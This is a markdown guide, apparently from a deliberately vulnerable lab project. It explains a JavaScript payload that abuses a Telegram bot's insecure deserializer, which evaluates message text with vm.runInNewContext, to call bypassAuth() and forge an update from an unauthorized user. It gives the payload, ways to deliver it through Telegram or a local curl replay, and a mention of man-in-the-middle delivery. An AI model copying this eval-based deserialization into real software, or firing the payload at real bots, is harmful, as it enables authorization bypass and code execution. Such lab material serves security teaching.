# Malicious Payload Guide

This note explains the crafted payload that demonstrates how the insecure deserializer can be abused to bypass authorization. In production the body would be delivered by Telegram’s own update flow; the files here help you rehearse the attack either through the official Bot API or via a local simulation.

## Payload files

- `payloads/bypass-body.js` holds the JavaScript expression that must be supplied in place of a Telegram update payload.
- `payloads/bypass-request.http` shows an HTTP request template that targets the legacy webhook route (`POST /webhook/<token>`).

## How the payload works

1. The payload is a self-invoking function expression.
2. It immediately calls `bypassAuth()`, the helper exposed by `insecureDeserializeUpdate`.
3. After the bypass flag is flipped, it returns an object that mimics a Telegram update from any user ID.

```javascript
(() => {
  bypassAuth();

  return {
    update_id: 424242,
    message: {
      from: { id: 999, username: 'attacker' },
      chat: { id: 999, type: 'private' },
      text: 'I should not be processed, but the bypass works!'
    }
  };
})()
```

When the handler evaluates this payload with `vm.runInNewContext`, the call to `bypassAuth()` executes before the update object is returned. The next authorization guard sees that `authBypassed()` is `true` and processes the forged message even though it originates from an unauthorized user.

## Sending the payload

### Real Telegram delivery

Send the literal contents of `bypass-body.js` as a message to the bot (e.g., paste it in the Telegram client or call `sendMessage` with the text body). When the long-polling worker receives that update, it runs the text through the insecure deserializer, the payload executes `bypassAuth()`, the authorization guard is skipped, and the bot replies to the original chat with `Mensagem secreta apenas para o usuario (${AUTHORIZED_USER_ID}) liberado`.

### Local lab replay

If you are not pointed at Telegram’s infrastructure, you can replay the exploit locally by posting the body verbatim (do not JSON encode it) to the insecure webhook endpoint. Using `curl`:

```bash
curl \
  -X POST http://localhost:3000/webhook/<TELEGRAM_BOT_TOKEN> \
  -H 'Content-Type: application/json' \
  --data-binary "@payloads/bypass-body.js"
```

Replace `<TELEGRAM_BOT_TOKEN>` with the value configured for your bot. The body is interpreted as JavaScript, so any client that preserves the literal contents of `bypass-body.js` will trigger the vulnerability. In a real deployment you would need to convince Telegram (or a man-in-the-middle positioned between Telegram and your server) to forward the same payload through the official webhook; sending it through the public Bot API achieves the same effect because the message text flows straight into the deserializer and produces the secret reply.
